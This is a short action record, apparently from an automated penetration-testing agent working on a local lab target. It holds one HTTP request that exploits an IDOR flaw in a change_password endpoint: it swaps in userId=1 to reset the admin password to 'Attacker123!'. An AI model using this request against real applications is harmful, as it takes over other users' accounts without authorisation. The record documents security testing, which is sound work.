# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 篡改userId=1尝试重置admin密码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect success:true if IDOR on change_password works","directly_call_identifier":"idor_change_password_userid1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g","https":"auto","method":"POST","post-params":"oldPassword=Test123!\u0026newPassword=Attacker123!\u0026confirmPassword=Attacker123!\u0026userId=1","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32855/api/change_password.php"},"human_readable_thought":"篡改userId=1尝试重置admin密码","next_movements":[{"content":"利用change_password接口IDOR篡改userId重置admin密码","id":"idor_change_password_exploit","op":"doing"}]}
```

